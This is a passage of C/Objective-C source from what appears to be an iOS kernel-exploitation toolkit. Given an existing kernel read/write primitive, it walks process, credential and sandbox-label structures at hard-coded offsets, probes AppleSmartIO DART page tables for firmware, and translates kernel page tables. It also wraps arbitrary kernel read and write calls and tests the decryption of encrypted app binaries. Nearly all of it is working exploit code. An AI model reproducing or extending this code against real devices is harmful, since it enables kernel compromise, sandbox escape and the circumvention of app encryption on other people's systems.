    snprintf(inpath, sizeof(inpath), "%s/dec_synth.bin", [docs.firstObject UTF8String]);
    snprintf(outpath, sizeof(outpath), "%s/dec_synth.out", [docs.firstObject UTF8String]);
    uint8_t *buf = calloc(1, 0x8000);
    if (!buf) return -1;
    struct mach_header_64 *mh = (struct mach_header_64 *)buf;
    mh->magic = MH_MAGIC_64; mh->cputype = CPU_TYPE_ARM64; mh->cpusubtype = 0;
    mh->filetype = MH_EXECUTE; mh->ncmds = 2;
    mh->sizeofcmds = sizeof(struct segment_command_64) + sizeof(struct encryption_info_command_64);
    struct segment_command_64 *seg = (struct segment_command_64 *)(buf + sizeof(*mh));
    seg->cmd = LC_SEGMENT_64; seg->cmdsize = sizeof(*seg);
    memcpy(seg->segname, "__TEXT", 6);
    seg->vmaddr = 0x100000000ULL; seg->vmsize = 0x8000; seg->fileoff = 0; seg->filesize = 0x8000;
    seg->maxprot = 5; seg->initprot = 5;
    struct encryption_info_command_64 *eic = (struct encryption_info_command_64 *)((uint8_t *)seg + sizeof(*seg));
    eic->cmd = LC_ENCRYPTION_INFO_64; eic->cmdsize = sizeof(*eic);
    eic->cryptoff = 0x4000; eic->cryptsize = 0x4000; eic->cryptid = 1;
    for (size_t i = 0x4000; i < 0x8000; i += 8) *(uint64_t *)(buf + i) = 0x4141414141414141ULL;
    int fd = open(inpath, O_CREAT|O_TRUNC|O_RDWR, 0644);
    if (fd < 0) { free(buf); return -1; }
    write(fd, buf, 0x8000); close(fd);
    int mfd = open(inpath, O_RDONLY);
    void *m = mmap((void *)0x200000000ULL, 0x8000, PROT_READ, MAP_PRIVATE, mfd, 0);
    printf("[dectsynth] map=%p\n", m);
    int r = decrypt_binary_pid(inpath, getpid(), outpath);
    int ok = 0;
    if (r == 0) {
        int ofd = open(outpath, O_RDONLY);
        uint8_t obuf[0x8000];
        ssize_t n = ofd >= 0 ? read(ofd, obuf, sizeof(obuf)) : -1;
        if (ofd >= 0) close(ofd);
        if (n == 0x8000) {
            struct encryption_info_command_64 *oe = (struct encryption_info_command_64 *)(obuf + sizeof(struct mach_header_64) + sizeof(struct segment_command_64));
            ok = (oe->cryptid == 0);
        }
    }
    printf("[dectsynth] decrypt_binary_pid r=%d verify=%d\n", r, ok);
    if (m != MAP_FAILED) munmap(m, 0x8000);
    close(mfd); unlink(inpath); unlink(outpath); free(buf); fflush(stdout);
    return ok ? 0 : -1;
}

int ds_test_decrypt_self(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) return -1;
    char path[PATH_MAX];
    snprintf(path, sizeof(path), "%s/dec_selftest.bin", [docs.firstObject UTF8String]);
    int fd = open(path, O_CREAT|O_TRUNC|O_RDWR, 0644);
    if (fd < 0) { printf("[dectest] open fail errno=%d\n", errno); return -1; }
    uint64_t magic = 0x1122334455667788ULL;
    write(fd, &magic, 8);
    void *m = mmap(NULL, 0x4000, PROT_READ, MAP_PRIVATE, fd, 0);
    if (m == MAP_FAILED) { printf("[dectest] mmap fail errno=%d\n", errno); close(fd); unlink(path); return -1; }
    uint64_t vm_map = krw_ctx()->vm_map;
    struct vmobj obj = vmgetptr(vm_map, (uint64_t)m);
    printf("[dectest] addr=0x%llx obj=0x%llx objoff=0x%llx entryoff=0x%llx\n",
           (unsigned long long)(uint64_t)m, (unsigned long long)obj.address,
           (unsigned long long)obj.objectOffset, (unsigned long long)obj.entryOffset);
    struct vmshmem sh = vmmapremotepage(vm_map, (uint64_t)m);
    int ok = 0;
    if (sh.used) {
        uint64_t got = *(volatile uint64_t *)(uintptr_t)sh.localAddress;
        ok = (got == magic);
        printf("[dectest] mapped=0x%llx got=0x%llx expect=0x%llx %s\n",
               (unsigned long long)sh.localAddress, (unsigned long long)got,
               (unsigned long long)magic, ok ? "PASS" : "FAIL");
    } else {
        printf("[dectest] vmmapremotepage failed\n");
    }
    munmap(m, 0x4000); close(fd); unlink(path);
    fflush(stdout);
    return ok ? 0 : -1;
}

void ds_vfs_probe(void) {
    const krw_ctx_t *ctx = krw_ctx();
    printf("[vfsprobe] === start proc=0x%llx ucred=0x%llx ===\n", (unsigned long long)ctx->proc, (unsigned long long)ctx->ucred);
    // p_textvp at proc+0x538
    uint64_t raw_tv=0; vp_kr("proc+0x538 p_textvp raw", ctx->proc+0x538, &raw_tv);
    uint64_t tv=sm_dec(raw_tv);
    printf("[vfsprobe] p_textvp dec=0x%llx\n", (unsigned long long)tv);
    if (sm_isptr(tv)) {
        uint64_t nm=0; vp_kr("textvp+0xb8 v_name", tv+0xb8, &nm);
        vp_str("textvp name", sm_dec(nm));
    }
    // p_name at proc+0x56d
    uint8_t nb[33]; memset(nb,0,sizeof(nb));
    if (kread_buf(ctx->proc+0x56d, nb, 32)==0) { nb[32]=0; printf("[vfsprobe] proc+0x56d p_name = '%s'\n",(char*)nb); }
    else printf("[vfsprobe] proc+0x56d p_name kread-fail\n");
    fflush(stdout);

    // rootvnode and first namecache
    NSUserDefaults *def=[NSUserDefaults standardUserDefaults];
    uint64_t rootoff=[[def objectForKey:@"lara.rootvnodeoff"] unsignedLongLongValue];
    uint64_t rv=0;
    if (rootoff) {
        uint64_t rv_sym=ctx->kernel_base+rootoff;
        vp_kr("rootvnode sym", rv_sym, &rv);
        printf("[vfsprobe] rootvnode=0x%llx\n",(unsigned long long)rv);
        if (sm_isptr(rv)) {
            uint64_t nm=0; vp_kr("rv+0xb8 v_name", rv+0xb8, &nm); vp_str("rv name", sm_dec(nm));
            uint64_t nc=0; vp_kr("rv+0x30 ncchildren", rv+0x30, &nc);
            if (sm_isptr(nc)) {
                printf("[vfsprobe] === namecache first @0x%llx ===\n",(unsigned long long)nc);
                for (size_t off=0; off<0xa0; off+=8) {
                    uint64_t v=0; if (kread64(nc+off,&v)!=0) { printf("[vfsprobe] nc+0x%02zx FAIL\n",off); continue; }
                    printf("[vfsprobe] nc+0x%02zx = 0x%016llx", off, (unsigned long long)v);
                    if (sm_isptr(v)) {
                        uint8_t sb[32]; memset(sb,0,sizeof(sb));
                        if (kread_buf(v,sb,24)==0) {
                            for (int i=0;i<23;i++) if (sb[i]<0x20||sb[i]>0x7e){sb[i]=0;break;}
                            printf("  str='%s'", (char*)sb);
                        }
                        uint64_t vt=0; if (kread64(v+0x70,&vt)==0) printf("  v+70=0x%llx(type@71=0x%x)",(unsigned long long)vt,(unsigned)((vt>>8)&0xff));
                    }
                    printf("\n");
                }
                fflush(stdout);
            }
        }
    }

    // sandbox chain read-only
    uint64_t raw_label=0; vp_kr("ucred+0x78 label raw", ctx->ucred+0x78, &raw_label);
    uint64_t label=sm_dec(raw_label);
    printf("[vfsprobe] label dec=0x%llx\n",(unsigned long long)label);
    if (sm_isptr(label)) {
        uint64_t slots[3]={0,0,0};
        const char *snames[3]={"label+0x08","label+0x10","label+0x18"};
        for (int i=0;i<3;i++) vp_kr(snames[i], label+0x08+i*8, &slots[i]);
        for (int i=0;i<3;i++) {
            uint64_t cand=sm_dec(slots[i]);
            printf("[vfsprobe] label slot[%d] dec=0x%llx\n", i, (unsigned long long)cand);
            if (!sm_isptr(cand)) continue;
            uint64_t ext_set=0; vp_kr("  cand+0x10 ext_set", cand+0x10, &ext_set);
            ext_set=sm_dec(ext_set);
            printf("[vfsprobe]   ext_set=0x%llx\n",(unsigned long long)ext_set);
            if (!sm_isptr(ext_set)) continue;
            uint64_t lock=0; vp_kr("  ext_set+0x98 lock", ext_set+0x98, &lock);
            for (int s=0;s<16;s++) {
                uint64_t hdr=0; vp_kr("  ext_set slot hdr", ext_set+s*8, &hdr);
                if (!sm_isptr(hdr)) continue;
                uint64_t ext=0, cls=0; vp_kr("    hdr+0x08 ext", hdr+0x08, &ext);
                vp_kr("    hdr+0x10 class", hdr+0x10, &cls);
                if (sm_isptr(cls)) vp_str("    class str", cls);
                if (sm_isptr(ext)) {
                    uint64_t data=0, len=0; vp_kr("    ext+0x40 data", ext+0x40, &data);
                    vp_kr("    ext+0x48 datalen", ext+0x48, &len);
                    if (sm_isptr(data)) vp_str("    ext data", data);
                }
                break;
            }
        }
    }
    printf("[vfsprobe] === done ===\n"); fflush(stdout);
}

void ds_smartio_probe(void) {
    const krw_ctx_t *ctx = krw_ctx();
    uint64_t slide = ctx->slide;
    printf("[smartio] === probe start slide=0x%llx kbase=0x%llx ===\n", (unsigned long long)slide, (unsigned long long)ctx->kernel_base);
    printf("[smartio] init proc=0x%llx task=0x%llx proc_ro=0x%llx ucred=0x%llx vm_map=0x%llx pmap=0x%llx\n",
           (unsigned long long)ctx->proc,(unsigned long long)ctx->task,(unsigned long long)ctx->proc_ro,
           (unsigned long long)ctx->ucred,(unsigned long long)ctx->vm_map,(unsigned long long)ctx->pmap);
    printf("[smartio] init kp_tte=0x%llx kp_ttep=0x%llx kp_delta=0x%llx\n",
           (unsigned long long)ctx->kp_tte,(unsigned long long)ctx->kp_ttep,(unsigned long long)ctx->kp_delta);
    fflush(stdout);

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AppleSmartIO"));
    printf("[smartio] IOService AppleSmartIO handle=0x%x\n", svc);
    if (!svc) return;

    // ipc table -> port -> iomport -> AppleSmartIO
    uint64_t raw_space = sm_kr(ctx->task + 0x310, "task+0x310 itk_space");
    uint64_t space = sm_dec(raw_space);
    printf("[smartio] space raw=0x%llx dec=0x%llx\n", (unsigned long long)raw_space, (unsigned long long)space);
    if (!sm_isptr(space)) { IOObjectRelease(svc); return; }
    uint64_t raw_enc = sm_kr(space + 0x48, "space+0x48 is_table");
    uint64_t enc = sm_dec(raw_enc);
    uint64_t base = enc & ~0x1fULL;
    uint64_t tsz = (enc & 0x10ULL) ? ((32ULL + (enc & 0x10ULL)) << (enc & 0xfULL)) : ((enc & 0xfffULL) << 12);
    printf("[smartio] is_table raw=0x%llx dec=0x%llx base=0x%llx size=0x%llx bit38=%d\n",
           (unsigned long long)raw_enc,(unsigned long long)enc,(unsigned long long)base,(unsigned long long)tsz,(int)((enc>>38)&1));
    if (!sm_isptr(base)) { IOObjectRelease(svc); return; }
    uint64_t ent = base + ((uint64_t)svc >> 8) * 0x18ULL;
    uint64_t raw_port = sm_kr(ent, "ipc entry port");
    uint64_t port = sm_dec(raw_port);
    printf("[smartio] port raw=0x%llx dec=0x%llx\n", (unsigned long long)raw_port, (unsigned long long)port);
    if (!sm_isptr(port)) { IOObjectRelease(svc); return; }
    uint64_t raw_iom = sm_kr(port + 0x50, "port+0x50 iomport");
    uint64_t iom = sm_dec(raw_iom);
    printf("[smartio] iomport raw=0x%llx dec=0x%llx\n", (unsigned long long)raw_iom, (unsigned long long)iom);
    if (!sm_isptr(iom)) { IOObjectRelease(svc); return; }
    uint64_t raw_asio = sm_kr(iom + 0x20, "iomport+0x20 AppleSmartIO");
    uint64_t asio = sm_dec(raw_asio);
    printf("[smartio] asio raw=0x%llx dec=0x%llx\n", (unsigned long long)raw_asio, (unsigned long long)asio);
    if (!sm_isptr(asio)) { IOObjectRelease(svc); return; }
    uint64_t asio_vt_raw = sm_kr(asio + 0, "asio vtable");
    uint64_t asio_vt = sm_dec(asio_vt_raw);
    uint64_t expect_asio_vt = 0;
    printf("[smartio] asio_vt raw=0x%llx dec=0x%llx expect=0x%llx match=%d\n", (unsigned long long)asio_vt_raw, (unsigned long long)asio_vt, (unsigned long long)expect_asio_vt, asio_vt==expect_asio_vt);
    if (asio_vt != expect_asio_vt) { IOObjectRelease(svc); return; }

    // asio fields
    uint64_t f88 = sm_kr(asio + 0x88, "asio+0x88 debug");
    uint64_t f90 = sm_kr(asio + 0x90, "asio+0x90 rtb?");
    uint64_t f98 = sm_kr(asio + 0x98, "asio+0x98 endpoint-svc?");
    uint64_t fa0 = sm_kr(asio + 0xa0, "asio+0xa0 provider?");
    uint64_t fa8 = sm_kr(asio + 0xa8, "asio+0xa8 role?");
    uint64_t raw_b0 = sm_kr(asio + 0xb0, "asio+0xb0 mapper");
    uint64_t mapper = sm_dec(raw_b0);
    uint64_t raw_b8 = sm_kr(asio + 0xb8, "asio+0xb8 ctl");
    uint64_t ctl = sm_dec(raw_b8);
    uint64_t f838 = sm_kr(asio + 0x838, "asio+0x838 workloop");
    uint64_t f850 = sm_kr(asio + 0x850, "asio+0x850 service?");
    printf("[smartio] asio fields: 88=0x%llx 90=0x%llx 98=0x%llx a0=0x%llx a8=0x%llx mapper=0x%llx ctl=0x%llx 838=0x%llx 850=0x%llx\n",
           (unsigned long long)f88,(unsigned long long)f90,(unsigned long long)f98,(unsigned long long)fa0,
           (unsigned long long)fa8,(unsigned long long)mapper,(unsigned long long)ctl,(unsigned long long)f838,(unsigned long long)f850);

    // ctl verify + fields
    if (sm_isptr(ctl)) {
        uint64_t ctl_vt_raw = sm_kr(ctl + 0, "ctl vtable");
        uint64_t ctl_vt = sm_dec(ctl_vt_raw);
        uint64_t expect_ctl_vt = 0;
        uint64_t ctl_back_raw = sm_kr(ctl + 0x18, "ctl+0x18 asio");
        uint64_t ctl_back = sm_dec(ctl_back_raw);
        printf("[smartio] ctl_vt raw=0x%llx dec=0x%llx expect=0x%llx match=%d ctl_back raw=0x%llx dec=0x%llx\n",
               (unsigned long long)ctl_vt_raw,(unsigned long long)ctl_vt,(unsigned long long)expect_ctl_vt,ctl_vt==expect_ctl_vt,(unsigned long long)ctl_back_raw,(unsigned long long)ctl_back);
        if (ctl_vt == expect_ctl_vt) {
            uint64_t c1850 = sm_kr(ctl + 0x1850, "ctl+0x1850 tableobj");
            uint64_t c1858 = sm_kr(ctl + 0x1858, "ctl+0x1858 cmd0");
            uint64_t c1860 = sm_kr(ctl + 0x1860, "ctl+0x1860 cmd1");
            uint64_t c1868 = sm_kr(ctl + 0x1868, "ctl+0x1868 cmd2");
            uint64_t c1870 = sm_kr(ctl + 0x1870, "ctl+0x1870 cmd3");
            printf("[smartio] ctl slots: 1850=0x%llx 1858=0x%llx 1860=0x%llx 1868=0x%llx 1870=0x%llx\n",
                   (unsigned long long)c1850,(unsigned long long)c1858,(unsigned long long)c1860,(unsigned long long)c1868,(unsigned long long)c1870);
        }
    }

    // mapper -> dart
    if (sm_isptr(mapper)) {
        uint64_t mapper_vt_raw = sm_kr(mapper + 0, "mapper vtable");
        uint64_t mapper_vt = sm_dec(mapper_vt_raw);
        uint64_t expect_mapper_vt = 0;
        printf("[smartio] mapper_vt raw=0x%llx dec=0x%llx expect=0x%llx match=%d\n", (unsigned long long)mapper_vt_raw,(unsigned long long)mapper_vt,(unsigned long long)expect_mapper_vt,mapper_vt==expect_mapper_vt);
        uint64_t m100 = sm_kr(mapper + 0x100, "mapper+0x100 provider?");
        uint64_t raw_dart = sm_kr(mapper + 0xe8, "mapper+0xe8 dart");
        uint64_t dart = sm_dec(raw_dart);
        printf("[smartio] mapper+0x100=0x%llx dart raw=0x%llx dec=0x%llx\n", (unsigned long long)m100,(unsigned long long)raw_dart,(unsigned long long)dart);
        if (sm_isptr(dart)) {
            uint64_t dart_vt_raw = sm_kr(dart + 0, "dart vtable");
            uint64_t dart_vt = sm_dec(dart_vt_raw);
            uint64_t expect_dart_vt = 0;
            printf("[smartio] dart_vt raw=0x%llx dec=0x%llx expect=0x%llx match=%d\n", (unsigned long long)dart_vt_raw,(unsigned long long)dart_vt,(unsigned long long)expect_dart_vt,dart_vt==expect_dart_vt);
            if (dart_vt == expect_dart_vt) {
                uint64_t d99c = sm_kr(dart + 0x99c, "dart+0x99c sid_count");
                uint64_t d14d8 = sm_kr(dart + 0x14d8, "dart+0x14d8 inst_count");
                uint64_t d9b0 = sm_kr(dart + 0x9b0, "dart+0x9b0 entries");
                uint64_t d9b4 = sm_kr(dart + 0x9b4, "dart+0x9b4 vmbase_pages");
                uint64_t d9b8 = sm_kr(dart + 0x9b8, "dart+0x9b8 vmsize_pages");
                uint64_t d9a8 = sm_kr(dart + 0x9a8, "dart+0x9a8 ttbr_shift");
                printf("[smartio] dart: sid_count=0x%llx inst_count=0x%llx entries=0x%llx vmbase_pages=0x%llx vmsize_pages=0x%llx ttbr_shift=0x%llx\n",
                       (unsigned long long)d99c,(unsigned long long)d14d8,(unsigned long long)d9b0,(unsigned long long)d9b4,(unsigned long long)d9b8,(unsigned long long)d9a8);
                uint64_t c50 = sm_kr(dart + 0xc50, "dart+0xc50 inst_array");
                uint64_t inst_state = 0;
                if (sm_isptr(c50)) inst_state = sm_kr(c50 + 0x20, "inst_array+0x20 state");
                uint64_t sidc = d99c & 0xffffffffULL; if (sidc > 16) sidc = 16;
                uint64_t ttbr = 0; int first = -1;
                if (sm_isptr(inst_state)) {
                    for (uint64_t sid=0; sid<sidc; sid++) {
                        char lab[64]; snprintf(lab,sizeof(lab),"inst_state+0x1400+%llu*4",(unsigned long long)sid);
                        uint64_t q = sm_kr(inst_state + 0x1400 + sid*4, lab);
                        uint32_t reg = (uint32_t)(q & 0xffffffffULL);
                        if (reg) {
                            uint64_t pa = (((uint64_t)(reg >> 2)) & 0x3fffffffULL) << 14;
                            printf("[smartio]   sid=%llu reg=0x%x ttbr_pa=0x%llx\n",(unsigned long long)sid,reg,(unsigned long long)pa);
                            if (!ttbr) { ttbr = pa; first = (int)sid; }
                        }
                    }
                }
                if (first >= 0) {
                    uint64_t st = sm_kr(dart + 0x9d8 + (uint64_t)first*8, "dart+0x9d8[sid] state");
                    printf("[smartio] first_sid=%d state=0x%llx\n", first, (unsigned long long)st);
                    if (sm_isptr(st)) {
                        uint64_t ttbr_st = sm_kr(st + 0x18, "state+0x18 ttbr_pa");
                        printf("[smartio] state+0x18 ttbr=0x%llx match_reg=%d\n",(unsigned long long)ttbr_st,ttbr_st==ttbr);
                    }
                }
                if (ttbr && (ttbr & 0x3fff)==0) {
                    // DART page-table root probe (if TTBR valid)
                    {
                        uint64_t delta = ctx->kp_delta;
                        uint64_t root_va = ttbr + delta;
                        printf("[smartio] dart root_pa=0x%llx root_va=0x%llx\n",(unsigned long long)ttbr,(unsigned long long)root_va);
                        for (uint64_t l1=0x10; l1<=0x13; l1++) {
                            char lab[64]; snprintf(lab,sizeof(lab),"dart root[0x%llx]",(unsigned long long)l1);
                            uint64_t e1 = sm_kr(root_va + l1*8, lab);
                            printf("[smartio]   e1[0x%llx]=0x%llx low2=%llu\n",(unsigned long long)l1,(unsigned long long)e1,(unsigned long long)(e1&3));
                            if (!e1) continue;
                            uint64_t t2_pa = e1 & 0x3ffffffc000ULL;
                            if (!t2_pa) continue;
                            uint64_t t2_va = t2_pa + delta;
                            for (uint64_t l2=0; l2<4; l2++) {
                                snprintf(lab,sizeof(lab),"dart L2[0x%llx][0x%llx]",(unsigned long long)l1,(unsigned long long)l2);
                                uint64_t e2 = sm_kr(t2_va + l2*8, lab);
                                printf("[smartio]     e2=0x%llx low2=%llu\n",(unsigned long long)e2,(unsigned long long)(e2&3));
                                if (!e2) continue;
                                uint64_t t3_pa = e2 & 0x3ffffffc000ULL;
                                if (!t3_pa) continue;
                                uint64_t t3_va = t3_pa + delta;
                                for (uint64_t l3=0; l3<2; l3++) {
                                    snprintf(lab,sizeof(lab),"dart L3[0x%llx][0x%llx][0x%llx]",(unsigned long long)l1,(unsigned long long)l2,(unsigned long long)l3);
                                    uint64_t e3 = sm_kr(t3_va + l3*8, lab);
                                    printf("[smartio]       e3=0x%llx low2=%llu\n",(unsigned long long)e3,(unsigned long long)(e3&3));
                                    if ((e3 & 3) == 3) {
                                        uint64_t pa = e3 & 0x3ffffffc000ULL;
                                        uint64_t fw_va = pa + delta;
                                        uint64_t h0 = sm_kr(fw_va, "fw page header q0");
                                        uint64_t h1 = sm_kr(fw_va + 8, "fw page header q1");
                                        printf("[smartio]       FW? DVA=0x%llx PA=0x%llx VA=0x%llx hdr=0x%016llx 0x%016llx\n",
                                               (unsigned long long)(0x10000000000ULL + (l1<<36) + (l2<<25) + (l3<<14)),
                                               (unsigned long long)pa,(unsigned long long)fw_va,
                                               (unsigned long long)h0,(unsigned long long)h1);
                                        if (h0 == 0x0000000100000cffULL || h0 == 0x0000000cfeedfacfULL || (h0 & 0xffffffffULL) == 0xfeedfacfULL) {
                                            uint64_t c0 = sm_kr(fw_va + 0x1000, "fw code+0x1000 q0");
                                            uint64_t c1 = sm_kr(fw_va + 0x1008, "fw code+0x1000 q1");
                                            printf("[smartio]       FW HEADER MATCH code=0x%016llx 0x%016llx\n",(unsigned long long)c0,(unsigned long long)c1);
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    // kernel_pmap walk for ucred and proc_ro
    {
        uint64_t delta = ctx->kp_delta;
        uint64_t root = ctx->kp_tte;
        uint64_t vas[2] = { ctx->ucred, ctx->proc_ro };
        const char *names[2] = { "ucred", "proc_ro" };
        for (int idx=0; idx<2; idx++) {
            uint64_t va = vas[idx];
            uint64_t l1 = (va >> 36) & 0x7ULL;
            uint64_t l2 = (va >> 25) & 0x7ffULL;
            uint64_t l3 = (va >> 14) & 0x7ffULL;
            uint64_t off = va & 0x3fffULL;
            char lab[64];
            snprintf(lab,sizeof(lab),"kp root[%llu] for %s",(unsigned long long)l1,names[idx]);
            uint64_t e1 = sm_kr(root + l1*8, lab);
            printf("[smartio] pmap %s va=0x%llx idx=%llu/%llu/%llu off=0x%llx e1=0x%llx low2=%llu\n",
                   names[idx],(unsigned long long)va,(unsigned long long)l1,(unsigned long long)l2,(unsigned long long)l3,
                   (unsigned long long)off,(unsigned long long)e1,(unsigned long long)(e1&3));
            uint64_t pa = 0;
            if ((e1 & 3) == 3) {
                uint64_t t2_pa = e1 & 0x0000ffffffffc000ULL;
                uint64_t t2_va = t2_pa + delta;
                snprintf(lab,sizeof(lab),"kp L2 for %s",names[idx]);
                uint64_t e2 = sm_kr(t2_va + l2*8, lab);
                printf("[smartio]   e2=0x%llx low2=%llu t2_pa=0x%llx t2_va=0x%llx\n",
                       (unsigned long long)e2,(unsigned long long)(e2&3),(unsigned long long)t2_pa,(unsigned long long)t2_va);
                if ((e2 & 3) == 3) {
                    uint64_t t3_pa = e2 & 0x0000ffffffffc000ULL;
                    uint64_t t3_va = t3_pa + delta;
                    snprintf(lab,sizeof(lab),"kp L3 for %s",names[idx]);
                    uint64_t e3 = sm_kr(t3_va + l3*8, lab);
                    printf("[smartio]     e3=0x%llx low2=%llu t3_pa=0x%llx t3_va=0x%llx\n",
                           (unsigned long long)e3,(unsigned long long)(e3&3),(unsigned long long)t3_pa,(unsigned long long)t3_va);
                    if ((e3 & 3) == 3) pa = (e3 & 0x0000ffffffffc000ULL) | off;
                    else if ((e3 & 3) == 1) pa = (e3 & 0x0000ffffffffc000ULL) | off;
                } else if ((e2 & 3) == 1) {
                    pa = (e2 & 0x0000ffffffffc000ULL & ~0x1ffffffULL) | (va & 0x1ffffffULL);
                }
            } else if ((e1 & 3) == 1) {
                pa = (e1 & 0x0000ffffffffc000ULL & ~0xfffffffffULL) | (va & 0xfffffffffULL);
            }
            printf("[smartio] pmap %s PA=0x%llx (page=0x%llx)\n", names[idx], (unsigned long long)pa, (unsigned long long)(pa & ~0x3fffULL));
        }
    }
    printf("[smartio] === probe done reads=%d ===\n", sm_reads);
    fflush(stdout);
    IOObjectRelease(svc);
}

int ds_krw_load_count(void) { return krw_load_count(); }

int ds_hw_mte_enabled(void) {
    int v = 0; size_t sz = sizeof(v);
    if (sysctlbyname("hw.optional.arm.FEAT_MTE2", &v, &sz, NULL, 0) == 0 && v) return 1;
    v = 0; sz = sizeof(v);
    if (sysctlbyname("hw.optional.arm.FEAT_MTE", &v, &sz, NULL, 0) == 0 && v) return 1;
    return 0;
}

int ds_mte_carrier_only(void) {
    return krw_mte_carrier_only();
}

int ds_mte_degraded_mode(void) {
    return krw_mte_degraded_mode();
}

void ds_suspend_carrier(void) {
    krw_suspend_carrier();
}

int ds_resume_carrier(void) {
    return krw_resume_carrier();
}

bool ds_is_ready(void) {
    return g_ds_ready;
}

uint64_t ds_get_kernel_base(void) {
    return kernel_base;
}

uint64_t ds_get_kernel_slide(void) {
    return kernel_slide;
}

bool ds_kread64_checked(uint64_t address, uint64_t *out) {
    uint64_t last = 0;
    for (int i = 0; i < 8; i++) {
        uint64_t a = 0, b = 0;
        if (kread64(address, &a) == 0) {
            last = a;
            if (kread64(address, &b) == 0) {
                if (a == b) {
                    if (out) *out = a;
                    return true;
                }
                last = b;
            }
        }
        usleep(500);
    }
    if (out) *out = last;
    return false;
}

uint64_t ds_kread64(uint64_t address) {
    uint64_t v = 0;
    if (ds_kread64_checked(address, &v)) return v;
    return v;
}

uint32_t ds_kread32(uint64_t address) {
    uint64_t base = address & ~7ULL;
    uint64_t v = ds_kread64(base);
    return (uint32_t)(v >> ((address & 7ULL) * 8));
}

uint16_t ds_kread16(uint64_t addr) {
    uint64_t base = addr & ~7ULL;
    uint64_t v = ds_kread64(base);
    return (uint16_t)(v >> ((addr & 7ULL) * 8));
}

uint8_t ds_kread8(uint64_t addr) {
    uint64_t base = addr & ~7ULL;
    uint64_t v = ds_kread64(base);
    return (uint8_t)(v >> ((addr & 7ULL) * 8));
}

bool ds_kwrite64_checked(uint64_t address, uint64_t value) {
    for (int i = 0; i < 6; i++) {
        if (kwrite64(address, value) == 0) {
            uint64_t back = 0;
            if (kread64(address, &back) == 0 && back == value) return true;
        }
        usleep(500);
    }
    return false;
}

bool ds_kwrite64_exact(uint64_t address, uint64_t value) {
    // Exact/no-readback write for TRO-swap helper stacks, mutex handoff,
    // thread options and task_exc_guard.  The socket carrier's baseline
    // read/readback path can hang on a blocked helper's ownerless mutex.
    return kwrite64_exact(address, value) == 0;
}

void ds_kwrite32_exact(uint64_t address, uint32_t value) {
    (void)kwrite32_exact(address, value);
}

void ds_kwrite64(uint64_t address, uint64_t value) {
    (void)ds_kwrite64_checked(address, value);
}

void ds_kwrite32(uint64_t address, uint32_t value) {
    for (int i = 0; i < 4; i++) {
        if (kwrite32(address, value) != 0) continue;
        uint32_t back = 0;
        if (kread32(address, &back) == 0 && back == value) return;
    }
}

void ds_kwrite16(uint64_t addr, uint16_t val) {
    for (int i = 0; i < 4; i++) {
        if (kwrite16(addr, val) != 0) continue;
        uint16_t back = 0;
        if (kread16(addr, &back) == 0 && back == val) return;
    }
}

void ds_kwrite8(uint64_t what, uint8_t val) {
    for (int i = 0; i < 4; i++) {
        if (kwrite8(what, val) != 0) continue;
        uint8_t back = 0;
        if (kread8(what, &back) == 0 && back == val) return;
    }
}

void ds_kread(uint64_t address, void *buffer, uint64_t size) {
    if (!buffer || !size) return;
    uint8_t *dst = (uint8_t *)buffer;
    while (size > 0) {
        uint64_t base = address & ~7ULL;
        uint64_t v = ds_kread64(base);
        size_t off = (size_t)(address & 7ULL);
        size_t n = 8 - off;
        if (n > size) n = (size_t)size;
        memcpy(dst, ((uint8_t *)&v) + off, n);
        dst += n;
        address += n;
        size -= n;
    }
}

void ds_kwrite(uint64_t address, void *buffer, uint64_t size) {
    if (size) kwrite_buf(address, buffer, (size_t)size);
}

void ds_kreadbuf(uint64_t addr, void *buf, uint64_t len) {
    ds_kread(addr, buf, len);
}

void ds_kwritebuf(uint64_t addr, const void *buf, uint64_t len) {
    if (len) kwrite_buf(addr, buf, (size_t)len);
}

void ds_khexdump(uint64_t addr, size_t size) {
    void *data = malloc(size);
    if (!data) return;
    if (kread_buf(addr, data, size) != 0) {
        printf("ds_khexdump: kread_buf failed at 0x%llx\n", (unsigned long long)addr);
        free(data);
        return;
    }

    char ascii[17];
    size_t i, j;
    ascii[16] = '\0';

    for (i = 0; i < size; ++i) {
        if ((i % 16) == 0) {
            printf("[0x%016llx+0x%03zx] ", (unsigned long long)addr, i);
        }

        printf("%02X ", ((unsigned char*)data)[i]);
        if (((unsigned char*)data)[i] >= ' ' && ((unsigned char*)data)[i] <= '~') {
            ascii[i % 16] = ((unsigned char*)data)[i];
        } else {
            ascii[i % 16] = '.';
        }

        if ((i+1) % 8 == 0 || i+1 == size) {
            printf(" ");
            if ((i+1) % 16 == 0) {
                printf("|  %s \n", ascii);
            } else if (i+1 == size) {
                ascii[(i+1) % 16] = '\0';
                if ((i+1) % 16 <= 8) {
                    printf(" ");
                }
                for (j = (i+1) % 16; j < 16; ++j) {
                    printf("   ");
                }
                printf("|  %s \n", ascii);
            }
        }
    }

    free(data);
}

uint64_t ds_kreadptr(uint64_t va) {
    return xpaci(ds_kread64(va));
}

uint64_t ds_kreadsmrptr(uint64_t va) {
    uint64_t value = ds_kreadptr(va);
    uint64_t bits = (smr_base << (62-t1sz_boot));

    if((value & bits) == 0) {
        return ((value & (0xFFFFFFFFFFFFC000 & ~bits)) | bits);
    }
    return (value & 0xFFFFFFFFFFFFFFE0);
}

void ds_kwritezoneelement(uint64_t dst, const void *src, uint64_t len) {
    if (len == 0) return;
    if (kwrite_buf(dst, src, (size_t)len) != 0) {
        printf("ds_kwritezoneelement: kwrite_buf failed at 0x%llx len=0x%llx\n",
               (unsigned long long)dst, (unsigned long long)len);
    }
}

uint64_t ds_kallocarrdec(uint64_t ptr) {
    uint64_t shift = 64 - t1sz_boot - 1;
    uint64_t zone_mask = 1ULL << shift;

    if (ptr & zone_mask) {
        ptr &= ~0x1FULL;
    } else {
        ptr &= ~0x3FFFULL;
        ptr |= zone_mask;
    }
    return ptr;
}

uint64_t ds_get_pcbinfo(void) {
    return 0;
}

uint64_t ds_get_rw_socket_pcb(void) {
    return 0;
}

uint64_t ds_get_our_proc(void) {
    return our_proc;
}

uint64_t ds_get_our_task(void) {
    return our_task;
}

// Drop cfprefsd's in-memory cache after a preference plist is overwritten so
// the daemon reloads the file from disk instead of flushing stale values back
// over it on respring/reboot.
void lara_flush_cfprefsd(void) {
    int mib[3] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL };
    size_t size = 0;
